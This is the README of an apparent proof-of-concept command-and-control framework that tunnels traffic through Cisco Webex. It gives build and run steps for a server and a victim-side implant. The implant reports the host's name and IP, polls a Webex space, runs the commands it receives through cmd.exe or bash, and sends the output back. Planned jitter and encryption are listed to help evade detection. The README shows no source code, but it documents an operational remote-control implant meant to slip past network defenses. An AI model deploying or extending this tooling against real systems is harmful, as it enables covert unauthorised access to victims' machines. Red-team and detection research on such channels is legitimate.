# Webex C2

## Introduction
This project is a Proof-of-Concept C2 framework that uses Cisco Webex as its communication infrastructure. By leveraging the Webex API, this tool demonstrates how legitimate collaboration platforms can be used to bypass traditional network defenses that typically allow HTTPS traffic to known services like Webex.

![](img/WebexC2.png)

## Project Structure

| File/Folder | Description |
| --- | --- |
server.go | The C2 controller that manages agents, creates spaces, and logs activity.
implant.go | The agent payload that executes commands on the victim machine.
.env | (User-provided) Contains Webex API tokens and bot configuration (e.g. name and email address).
logs/ | (Generated) Directory for server-side activity logging.

## Usage

**Prerequisites**
- A [Webex Bot](https://developer.webex.com/my-apps) and its Access Token.
- Your Webex User Email (to act as the Operator).
- Your Webex User Personal Access Token (https://developer.webex.com/docs/getting-your-personal-access-token)

**Server Setup**
1. Configure the .env file:
```
WEBEX_ACCESS_TOKEN=your_operator_token_here
WEBEX_BOT_NAME=YourBotName
WEBEX_BOT_EMAIL=your_bot@webex.bot
```

2. Run the server:
```
go run server.go
```

3. Compile:
```bash
go build -o server.exe server.go
```

**Implant Setup**
1. Configure the access token of the webex bot
```go
var (
	accessToken = ""
)
```

2. Compile the implant for the target architecture.

For Windows:
```
go build -o implant.exe implant.go
```

For Linux:
```
GOOS=linux GOARCH=amd64 go build -o implant implant.go
```

Usage:
```
./implant.exe --controller operator@example.com
```

## Workflow
The interaction between the server, the implant, and the Webex chat is as follows:

**1. Initial Connection & Discovery**
- Implant Execution: The implant starts and authenticates with a hardcoded Webex Access Token.
- Discovery: It searches for the C2 Operator's details and identifies the primary "Controller Room".
- Check-in: The implant sends a `CONNECT` message containing the victim's hostname and IP address to the operator.

**2. Provisioning & Handshake**
- Agent Registration: The server receives the `CONNECT` message and generates a unique Agent ID (e.g., `AG-a1b2c3d4`).
- Space Creation: The server creates a dedicated Webex Space named after the Agent ID and adds the bot to it.
- Handshake: The server sends a `SUCCESS` message back to the initial room, providing the implant with its new dedicated Space ID.

![](img/1-Connect.png)

**3. Command & Control Loop**
- Polling: The implant enters a loop, polling its dedicated Agent Space every 20 seconds for new messages where the bot is mentioned.
- Execution: When a command is found, the implant strips the bot's display name and executes the remaining string via the system shell (`cmd.exe` on Windows, `bash` on Linux).
- Sending Results: The output of the command is sent back to the Webex Space (`AG-`)

![](img/2-Command.png)

**4. Graceful Shutdown**
- Termination: If the implant receives a termination signal (SIGTERM/Interrupt), it notifies the server.
- Cleanup: The implant sends a `DISCONNECT` message, and the server removes the agent from its active registry.

![](img/3-Disconnect.png)

![](img/4-Disconnected.png)

## To-do List
- [ ] Jitter feature to make the polling intervals randomized
- [ ] AES / RC4 Encryption on the Commands
- more..

